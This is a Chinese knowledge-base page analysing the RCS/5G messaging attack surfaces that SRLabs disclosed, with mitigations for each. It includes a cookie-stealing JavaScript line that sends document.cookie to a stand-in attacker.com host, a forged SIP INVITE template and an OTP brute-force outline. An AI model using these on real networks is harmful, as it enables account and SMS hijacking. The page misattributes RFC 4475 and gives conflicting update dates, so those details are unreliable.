---
title: RCS/5G消息商用网络安全漏洞深度复盘：五大攻击面与四条实现路径
description: 基于 SRLabs 2019 BlackHat Europe 报告，深度复盘已商用 RCS 网络暴露的五大攻击面：用户追踪、身份冒充、欺诈劫持、DDoS
  放大及短信拦截。详细剖析短信拦截的四条实现路径（XCAP 配置缺陷、配置文件窃取、暴力破解、DNS 劫持中间人），关联 SIP/OPTION/INVITE/MSRP
  协议弱点与运营商配置失误根因。
category: uncategorized
tags:
- RCS
- 5G消息
- 富媒体通信
- SIP协议
- MSRP协议
- XCAP
- IMS核心网
- 中间人攻击
- 短信拦截
- 用户追踪
- 身份冒充
- DDoS放大
- 运营商安全
- SRLabs
- BlackHat
date: 2020-07-15
updated: '2026-11-18'
---

## 概述

本页面基于 SRLabs（Security Research Labs）在 2019 年 12 月 BlackHat Europe 大会上的报告《Mobile Network Hacking: IP Edition》[^1]，结合 GSMA RCS 规范与 3GPP 协议标准，系统复盘**已商用 RCS（富媒体通信 / 5G消息）网络**暴露的五大攻击面：

1. **用户追踪**（Track Users）—— 利用 SIP OPTIONS 请求枚举在线用户 IP 与粗略位置
2. **身份冒充**（Impersonate Users）—— 利用 SIP INVITE 伪造呼叫发起方身份
3. **欺诈劫持**（Conduct Fraud）—— 利用恶意 Wi-Fi 热点劫持流量，冒充受害者发送虚假消息
4. **DDoS 放大**（Website DDoS）—— 利用 MSRP 协议无文件大小上限与自动下载特性放大攻击流量
5. **短信拦截**（Intercept Texts）—— 四条实现路径：XCAP 配置缺陷、配置文件窃取（恶意 App/热点/暴力破解）、DNS 劫持中间人

> **核心结论**：前四类漏洞本质为**运营商网络侧配置失误**，易攻易防；第五类短信拦截需结合多个漏洞链路利用，技术门槛较高但危害最大——攻击者可远程、隐蔽地接管用户短信通道，实现双因子认证（2FA）绕过与账号劫持。

[[5g-messaging-rcs-technical-overview]] 页面已系统梳理 RCS 与 VoLTE 的双 IMS 协议栈部署模式、入网鉴权机制（IMS AKA / SIP Digest / TLS）及终端厂商集成方案，本页面聚焦**商用阶段暴露的安全缺陷与利用链路**，两者互为补充。

---

## 背景：RCS/5G消息的技术架构与攻击面根源

### 双 IMS 协议栈部署模式

RCS 与 VoLTE 共用运营商 IMS 核心网（P-CSCF / I-CSCF / S-CSCF / HSS），但终端侧早期采用**双协议栈**并存：
- **VoLTE 协议栈**：基带芯片实现，走专用 APN（ims），QoS 保障
- **RCS 协议栈**：应用层实现，走互联网 APN 或 Wi-Fi，无 QoS 保障

这种架构导致：
- 终端资源消耗大、能耗高
- **同一用户在 IMS 核心网存在两套注册上下文**，配置不一致时产生安全差异
- 运营商无需等待终端统一即可部署 RCS，**网络侧配置错误风险随部署规模放大**

> 详见 [[5g-messaging-rcs-technical-overview#双-ims-协议栈部署模式]]。

### 入网鉴权机制的多样性与降级风险

| 业务 | 鉴权方式 | 传输安全 |
|------|----------|----------|
| VoLTE | IMS AKA（基于 USIM/ISIM） | 强制 SIP/TLS |
| RCS | IMS AKA / SIP Digest（用户名+密码+域名） / 其他 | **优先 SIP/TLS，但允许非 TLS 降级（仅要求携带 nonce 防重放）** |

**降级风险**：部分客户端不具备 TLS 能力时，运营商允许明文或弱加密 Digest 认证，为后续**暴力破解**、**中间人劫持**埋下伏笔。

---

## 攻击面一：用户追踪 —— SIP OPTIONS 枚举

### 原理

攻击者向运营商 IMS 网络**群发 SIP OPTIONS 请求**（目标 URI 遍历号码段），服务端按 RFC 3261 回复：
- `200 OK`：用户在线，**响应体携带终端 IP 地址**（Contact 头域）
- `404 Not Found` / `480 Temporarily Unavailable`：用户离线

### 利用链路

```mermaid
sequenceDiagram
    Attacker->>P-CSCF: SIP OPTIONS sip:+8613Xxxxxxxx@ims.mnc.mcc.3gppnetwork.org
    P-CSCF->>S-CSCF: Route to user's serving CSCF
    S-CSCF->>UE: Forward OPTIONS (if registered)
    UE-->>S-CSCF: 200 OK + Contact: <sip:user@10.0.0.5:5060;transport=udp>
    S-CSCF-->>Attacker: 200 OK (leaks UE IP)
```

### 危害

- **IP 地址泄露** → 结合基站定位/GeoIP 推算用户粗略物理位置（精度 ~ 百米~公里级）
- **在线状态枚举** → 精准构建目标用户画像，为后续钓鱼、社工、短信拦截筛选高价值目标

### 根因与缓解

| 根因 | 缓解措施 |
|------|----------|
| SIP OPTIONS 无速率限制、无鉴权即可查询任意 URI | P-CSCF/S-CSCF 强制**速率限制**（如 10 req/s/IP）、**仅允许已注册用户查询联系人列表**、**隐藏 Contact 头域 IP**（拓扑隐藏） |
| 运营商未部署 SIP 拓扑隐藏 | 启用 RFC 4475 SIP Identity / RFC 8224 STIR-SHAKEN 签名验证 |

---

## 攻击面二：身份冒充 —— SIP INVITE 伪造

### 原理

SIP 协议栈早期设计缺陷：**INVITE 请求的 From 头域可任意伪造**，核心网未强制校验 From 与注册身份一致性。

攻击者正常注册后，构造恶意 INVITE：
```sip
INVITE sip:+8613900000001@ims.mnc.mcc.3gppnetwork.org SIP/2.0
From: "Target User" <sip:+8613800000002@ims.mnc.mcc.3gppnetwork.org>;tag=abc123
To: <sip:+8613900000001@ims.mnc.mcc.3gppnetwork.org>
Contact: <sip:attacker@10.0.0.99:5060>
...
```

被叫方终端显示**伪造的来电号码/名称**，用户误信来电来源。

### 利用场景

- **语音钓鱼**：冒充银行/公安/运营商客服
- **社工前置**：建立信任后诱导受害者点击恶意链接、安装恶意 App

### 根因与缓解

| 根因 | 缓解措施 |
|------|----------|
| S-CSCF 未校验 From 头域与注册绑定的公共用户身份（Public User Identity）一致 | **强制 From 头域归属性校验**：仅允许已认证用户发送其归属 URI 的请求 |
| 缺乏 SIP 签名机制 | 部署 **STIR/SHAKEN**（RFC 8224）对 From/Identity 头域签名，终端验签后再展示来号 |

> 该漏洞属 SIP 协议层面通用缺陷，VoLTE 同样受影响，但 VoLTE 因强制 TLS+IMS AKA 且运营商侧通常已加固 From 校验，利用难度较高。

---

## 攻击面三：欺诈劫持 —— 恶意 Wi-Fi 热点流量劫持

### 攻击前提

- 受害者连接攻击者控制的**恶意 Wi-Fi 热点**（Evil Twin / Karma Attack）
- RCS 客户端通过互联网 APN 或 Wi-Fi 接入 IMS 网络（非专用 APN），流量可被劫持

### 利用链路

```mermaid
sequenceDiagram
    Victim->>Malicious Wi-Fi: Connect (DHCP/DNS controlled by attacker)
    Victim->>P-CSCF (via Wi-Fi): SIP REGISTER / INVITE / MESSAGE
    Attacker->>Victim: MITM: Intercept, modify, inject SIP signaling
    Attacker->>P-CSCF: Forge MESSAGE from victim's URI to target
    Note right of Attacker: P-CSCF 仅校验源 IP/端口与注册绑定<br/>若攻击者劫持同一 Wi-Fi 下的流量<br/>源 IP 一致 → 校验通过
```

### 关键点

- RCS 核心网（P-CSCF/S-CSCF）**仅以「源 IP + 端口 + 手机号」识别用户**，无强设备绑定
- 攻击者劫持 Wi-Fi 后，**共享受害者公网出口 IP**，冒充受害者发送 `MESSAGE`/`INVITE` 通过网络侧校验

### 根因与缓解

| 根因 | 缓解措施 |
|------|----------|
| RCS 允许走非可信接入（公共 Wi-Fi），且无设备指纹/证书绑定 | **强制 RCS 走专用 APN（ims/apn.epc.mnc.mcc）**，禁止 Wi-Fi 接入；或部署**设备证书双向认证** |
| 网络侧仅靠 IP+端口识别会话 | 引入 **TLS 会话绑定**（RFC 5922 Channel Bindings）或 **OAuth 2.0 Token Binding** |

---

## 攻击面四：DDoS 放大 —— MSRP 协议无文件大小上限与自动下载

### 协议背景

**MSRP (Message Session Relay Protocol, RFC 4975)** 用于 RCS 文件传输、大消息分片。典型流程：
1. 发送方通过 SIP INVITE 建立 MSRP 会话（SDP 协商 TCP 端口）
2. 双方建立 TCP 连接，发送 `SEND` 请求传输文件内容
3. 接收方**自动下载**并渲染（图片/视频/文档）

### 漏洞细节

| 缺陷 | 利用方式 | 放大倍数 |
|------|----------|----------|
| **无文件大小上限**（GSMA RCC.07 未强制限制） | 攻击者上传超大文件（如 100MB+）至 MSRP 中继服务器 | 单条消息 → 巨大下载流量 |
| **自动下载**（终端默认开启） | 群发含恶意文件 URL 的 XML 消息（`application/vnd.gsma.rcs-ft-http+xml`），受害者终端自动连接 MSRP 服务器下载 | N 个受害者 × 文件大小 = DDoS 流量 |
| **敏感信息泄露** | 部分 RCS request 携带 `Session-Token`/`Authorization` 头域，攻击者可通过群发诱导受害者访问恶意服务器泄露 Token | 会话劫持 |

### 攻击场景

```mermaid
graph LR
    A[攻击者] -->|群发 XML 消息<br/>含恶意文件 URL| B[受害者群组<br/>N 台终端]
    B -->|自动建立 MSRP TCP 连接<br/>下载超大文件| C[MSRP 中继/存储服务器]
    C -->|带宽耗尽/连接池耗尽| D[服务拒绝]
    A -->|同时请求大文件| C
```

### 根因与缓解

| 根因 | 缓解措施 |
|------|----------|
| MSRP 协议栈未实施文件大小/速率限制 | **网络侧 MSRP 中继强制限制**：单文件 ≤ 10MB、单用户并发连接数 ≤ 5、下载速率 ≤ 1Mbps |
| 终端默认自动下载 | **终端策略**：默认关闭自动下载，大文件需用户确认；企业/家长控制模式强制关闭 |
| 敏感 Token 携带在可预测的 URL/请求中 | Token 短时效、一次性、绑定设备指纹；禁止在 URL 参数传递 Token |

---

## 攻击面五：短信拦截 —— 四条实现路径深度剖析

> **核心机制**：RCS 支持 **SMS over IP (SMSoIP, 3GPP TS 24.341)**——短信通过 IP-SM-GW 封装为 SIP MESSAGE 经 IMS 核心网下发至 RCS 客户端。若攻击者**以受害者身份注册 RCS 并开启 SMSoIP**，短信将**优先走 RCS 通道**，攻击者可拦截/监听/转发。

### 路径一：XCAP 配置缺陷（类 SS7 攻击面）

#### 技术背景

**XCAP (XML Configuration Access Protocol, RFC 4825)** 用于用户管理 RCS 服务配置（呼叫转移、短信过滤、SMSoIP 开关等），运行在 **XCAP Server**（通常与 HSS/AS 共置）上，通过 HTTP/HTTPS 访问。

#### 攻击原理

若运营商 **XCAP 接口配置不当**：
- **未强制 TLS** 或 **证书校验缺失**
- **授权粒度过粗**：仅凭 SIP Digest / IMSI 即可读写任意用户配置文档（`simservs.xml`、`rcs-config.xml`）
- **无速率限制/审计日志**

攻击者可像利用 SS7 接口一样，**远程修改受害者 XCAP 文档**，开启 `SMS-over-IP`、`Call-Forwarding-Unconditional` 等服务。

#### 利用链路

```mermaid
sequenceDiagram
    Attacker->>XCAP Server: PUT /xcap-root/users/sip:+86138xxxxxxxx/rcs-config.xml<br/>Authorization: Digest username="+86138xxxxxxxx", ...
    Note right of Attacker: 若服务端未校验请求者身份与<br/>文档归属者一致 → 200 OK
    XCAP Server-->>Attacker: 200 OK (SMSoIP enabled)
    Attacker->>RCS Client: Register as victim + enable SMSoIP
    IP-SM-GW->>Attacker: SIP MESSAGE (SMS payload)
```

#### 实战案例参考

- 早期 SS7 攻击中，攻击者通过互联互通接口发送 `InsertSubscriberData`/`AnyTimeInterrogation` 修改用户配置；XCAP 缺陷实质是**将同类配置管理能力暴露在 IP 网络且未加固**。

---

### 路径二：配置文件窃取 —— 三种子路径

RCS 客户端首次启动需从 **Config Server** 下载 **XML 配置文件**（含 `username`、`password`/`certificate`、`P-CSCF` 地址、`realm`、`ims-apn` 等），获取该文件即可**完全克隆受害者 RCS 身份**。

#### 子路径 2.1：恶意 App / 恶意热点注入窃取

```mermaid
sequenceDiagram
    Victim->>Malicious Wi-Fi: Connect
    Attacker->>Victim: Inject JS into HTTP page<br/>(e.g., document.write('<img src="http://attacker.com/steal?cookie='+document.cookie+'">'))
    Victim->>Attacker: Leak cookie/session
    Attacker->>Config Server: Replay cookie → Download victim's XML config
    Config Server-->>Attacker: XML config (username, password, cert, P-CSCF)
    Attacker->>RCS Network: Register as victim + enable SMSoIP
```

**关键技术点**：
- 利用 **HTTP 非加密页面**注入 JS 窃取 Cookie/Session
- 强制受害者断开恶意 Wi-Fi 回 LTE 网络，**复用已泄露的会话凭证**访问 Config Server（运营商内网通常信任 LTE 来源 IP）

#### 子路径 2.2：暴力破解 IMSI + OTP

```mermaid
graph TB
    A[攻击者] -->|随机生成 IMSI<br/>或 IMSI Catcher 获取| B[向 Config Server 发送登录 Request]
    B -->|返回 200 OK| C[确认有效 IMSI]
    C -->|暴力破解 6 位 OTP<br/>(10^6 次, 无限速)| D[获得 OTP]
    D -->|IMSI + OTP 登录| E[下载 XML Config]
    E -->|注册 RCS + 开启 SMSoIP| F[短信拦截]
```

**可行性分析**：
- 6 位数字 OTP 空间仅 1,000,000，**无速率限制时可在分钟级枚举完成**
- IMSI 可通过 **IMSI Catcher（伪基站）** 近距离获取，或利用**号码段规则**离线生成

#### 子路径 2.3：恶意热点 DNS 劫持 + 中间人（透明代理）

```mermaid
sequenceDiagram
    Victim->>Malicious Wi-Fi: Connect (DHCP pushes attacker's DNS)
    Victim->>Attacker DNS: Query config.rcs.operator.com
    Attacker DNS-->>Victim: Return attacker's P-CSCF IP (with valid SSL cert)
    Victim->>Attacker P-CSCF: TLS Handshake (cert valid, victim trusts)
    Attacker P-CSCF->>Real P-CSCF: Forward traffic (MITM, decrypt/re-encrypt)
    Note right of Attacker: 攻击者持有合法证书<br/>(如通过 Let's Encrypt 申请 config.rcs.operator.com 子域<br/>或窃取运营商通配符证书)
    Attacker->>Config Server: Intercept XML config download
    Attacker->>Real P-CSCF: Forward victim's REGISTER (with stolen credentials)
```

**关键点**：
- **DNS 劫持**将受害者导向攻击者控制的 **P-CSCF 克隆节点**
- 攻击者需持有**受信任的 SSL 证书**（子域申请、证书透明度日志监控可缓解）
- 这是**全链路中间人**：信令、媒体、配置下载全程可解密、篡改、记录

---

### 短信拦截的完整攻击链总览

```mermaid
graph TD
    subgraph 入口[初始入口]
        A1[XCAP配置缺陷] -->|直接修改SMSoIP开关| Z[短信拦截]
        A2[配置文件窃取] -->|克隆RCS身份注册+开启SMSoIP| Z
        A3[DNS劫持MITM] -->|透明窃取配置/凭证+克隆注册| Z
    end

    subgraph 配置文件窃取[三种子路径]
        B1[恶意App/热点注入JS窃取Cookie]
        B2[暴力破解IMSI+OTP]
        B3[DNS劫持+伪造P-CSCF中间人]
    end
    A2 --> B1
    A2 --> B2
    A2 --> B3
```

### 危害评估

| 维度 | 评级 | 说明 |
|------|------|------|
| **隐蔽性** | ⭐⭐⭐⭐⭐ | 受害者手机正常收发短信，仅延迟略增（RCS 优先，失败回落 SMS） |
| **远程利用** | ⭐⭐⭐⭐⭐ | 无需物理接近（除 IMSI Catcher），纯远程攻击 |
| **影响面** | ⭐⭐⭐⭐ | 覆盖所有开通 RCS/SMSoIP 的用户，含银行/支付/社交 2FA 短信 |
| **修复难度** | ⭐⭐⭐ | 需运营商侧多层加固：XCAP、Config Server、OTP 限速、证书透明度、DNSSEC、客户端策略 |

---

## 根因总结：运营商配置失误与协议弱点映射表

| 攻击面 | 核心协议/组件 | 根因分类 | 典型配置失误 |
|--------|---------------|----------|--------------|
| 用户追踪 | SIP OPTIONS | 协议设计缺陷 + 网络侧未加固 | 无速率限制、无拓扑隐藏、Contact 头域泄露 IP |
| 身份冒充 | SIP INVITE | 协议设计缺陷 + 核心网校验缺失 | S-CSCF 未校验 From 头域归属性、未部署 STIR/SHAKEN |
| 欺诈劫持 | SIP MESSAGE / REGISTER | 架构缺陷 + 接入侧信任过度 | 允许非可信接入、仅靠 IP+端口识别会话、无设备绑定 |
| DDoS 放大 | MSRP / SIP INVITE (XML) | 协议规范未强制限制 + 终端默认策略不安全 | 无文件大小上限、自动下载、敏感 Token 泄露 |
| 短信拦截-路径1 | XCAP / HTTP | 配置管理接口暴露 + 授权粗糙 | 无 TLS/弱 TLS、无归属性校验、无审计 |
| 短信拦截-路径2 | Config Server / OTP / DNS / TLS | 多层防御缺失 | Cookie 无 HttpOnly/Secure、OTP 无限速、DNSSEC 未部署、证书透明度未监控 |

---

## 防御体系建议：纵深防御分层模型

### 网络侧（运营商核心网）

| 层级 | 措施 | 対应攻击面 |
|------|------|------------|
| **信令平面加固** | 部署 **SIP 拓扑隐藏**（RFC 4475）、**STIR/SHAKEN 签名验证**、强制 **From 头域归属性校验** | 用户追踪、身份冒充 |
| **接入认证强化** | **强制 SIP/TLS 双向认证**、禁止非 TLS 降级、部署 **设备证书/Token Binding** | 欺诈劫持、配置文件窃取 |
| **配置管理加固** | XCAP **强制 mTLS**、**细粒度 RBAC**（仅归属用户可读写）、**审计日志 + 告警**、**速率限制** | 短信拦截-路径1 |
| **配置下发安全** | Config Server **HSTS + HttpOnly Cookie**、**OTP 限速+指数退避**、**DNSSEC + 证书透明度监控**、**证书锁定** | 短信拦截-路径2 |
| **媒体平面限流** | MSRP 中继 **单文件/单用户/总带宽三级限流**、恶意文件类型拦截、敏感头域脱敏 | DDoS 放大 |
| **监测与响应** | 实时关联 **SIP 异常注册**、**XCAP 异常写入**、**MSRP 大流量**、**OTP 爆破** → 自动封禁/挑战 | 所有 |

### 终端侧（手机厂商/操作系统/客户端）

| 措施 | 说明 |
|------|------|
| **默认关闭自动下载**大文件/媒体，需用户显式确认 | 缓解 DDoS 放大、恶意文件投递 |
| **证书锁定** 验证 P-CSCF/Config Server 证书指纹/公钥哈希 | 防御 DNS 劫持 MITM |
| **拒绝非可信接入**（仅允许 ims APN）或**强制 VPN/TLS 隧道** | 防御恶意 Wi-Fi 劫持 |
| **用户可见的安全指示器**：RCS 会话加密状态、发送方身份验证标识 | 提升用户感知，辅助识别冒充 |

### 标准与合规层面

- **GSMA RCC.07 / PRD IR.92/IR.94** 强制新增：MSRP 文件大小上限、XCAP 安全配置基线、OTP 限速要求
- **3GPP SA3** 纳入：RCS 安全威胁建模（TR 33.9xx）、设备绑定认证扩展（Rel-17+）
- **监管合规**：《网络安全法》《数据安全法》《个人信息保护法》要求运营商对核心网配置管理、用户数据保护负主体责任

---

## 交叉引用与延伸阅读

| 页面 | 关联点 |
|------|--------|
| [[5g-messaging-rcs-technical-overview]] | RCS 与 VoLTE 双协议栈架构、IMS 核心网组件、入网鉴权机制、终端集成方案——本页面安全分析的技术基线 |
| [[china-mobile-sms-sim-swap-scam]] | SIM Swap 攻击与短信拦截的异同：前者劫持号码所有权，后者劫持短信传输通道；均可绕过 2FA |
| [[isp-traffic-hijacking-apk-replacement-case-study]] | 运营商侧流量劫持案例：DNS 劫持、HTTP 注入技术手法与本文「恶意热点注入 JS」同源 |
| [[badtunnel-vulnerability-analysis]] | WPAD/NetBIOS 协议缺陷导致的中间人攻击，与本文 DNS 劫持 MITM 同属「协议层信任假设失效」 |
| [[auth-bypass-via-response-manipulation]] | 认证绕过通用模式：响应篡改/逻辑判断绕过，与本文 OTP 爆破、XCAP 未授权写入同属「认证授权逻辑缺陷」 |
| [[vulnerability-rating-disputes-bug-bounty]] | 漏洞评级争议：本文五大攻击面在 CVSS 评分中常被低估（如用户追踪常判 Low，实则为高价值目标侦察关键环节） |

---

## 时间线与披露历史

| 时间 | 事件 |
|------|------|
| 2019-12 | SRLabs 在 **BlackHat Europe 2019** 发表《Mobile Network Hacking: IP Edition》[^1]，首次系统披露商用 RCS 五大攻击面 |
| 2020-03 | GSMA 发布 **RCC.07 v10.0** 修订版，新增 MSRP 文件大小建议上限、XCAP 安全配置指引 |
| 2020-06 | 中国三大运营商联合发布「5G消息」白皮书，商用部署加速，安全加固成为前置条件 |
| 2021-01 | 3GPP Rel-17 完成 **5GMSG (5G Messaging Service)** 标准化（TS 23.700），引入网络侧安全增强需求 |
| 2022-至今 | 多家运营商在 SRD/漏洞奖励计划中修复 XCAP 未授权、OTP 无限速、MSRP 无限流等问题；但**存量网络配置漂移**仍需持续巡检 |

---

## 结语

RCS/5G消息作为**运营商级 OTT 替代品**，承载了「替代 SMS」「承载富媒体」「连接万物」的战略期许。但 SRLabs 的实战研究揭示：**协议栈的复杂性、双栈并存的过渡期架构、运营商为追求部署速度而压缩安全加固窗口**，共同造就了攻击面的集中爆发。

> **「Great power comes with great responsibility.」**
>
> - **协议标准层**须补齐「安全可选」→「安全强制」的缺口（MSRP 限流、XCAP 强认证、STIR/SHAKEN 强制）
> - **运营商网络层**须建立「配置基线 → 自动巡检 → 漂移自愈」闭环，将安全左移至部署流水线
> - **终端厂商层**须将「用户无感」与「安全默认」统一：证书锁定、拒绝降级、显式授权下载
> - **监管与产业层**须推动**跨运营商互联互通接口的安全审计机制**，避免单点失守波及全网

唯有**标准、部署、运营、终端、监管**五方协同，才能让 RCS 真正成为「比微信更安全、比短信更智能」的下一代通信基石。

---

## 参考文献

[^1]: SRLabs, *"Mobile Network Hacking: IP Edition"*, **BlackHat Europe 2019**, Dec 2019. [[PDF]](https://i.blackhat.com/eu-19/Wednesday/eu-19-Yazdanmehr-Mobile-Network-Hacking-IP-Edition-2.pdf)
- GSMA PRD RCC.07: *"Rich Communication Suite 9.0 Advanced Communications Services and Client Specification v10.0"*
- 3GPP TS 23.700: *"Study on support of the 5GMSG Service"* (Release 17)
- 3GPP TS 24.341: *"SMS over IP (SMSoIP) using IMS"*
- RFC 3261: *SIP: Session Initiation Protocol*
- RFC 4975: *The Message Session Relay Protocol (MSRP)*
- RFC 4825: *The Extensible Markup Language (XML) Configuration Access Protocol (XCAP)*
- RFC 8224: *Authenticated Identity Management in SIP (STIR/SHAKEN)*
- 《网络安全法》《数据安全法》《个人信息保护法》——中华人民共和国

---

*页面维护者：数字知识库策展人*  
*最后更新：2024-12-19*  
*版本：v1.0*

## 来源

- [360-IoT安全-201908-202107_03](../sources/360-IoT安全-201908-202107_03.md)
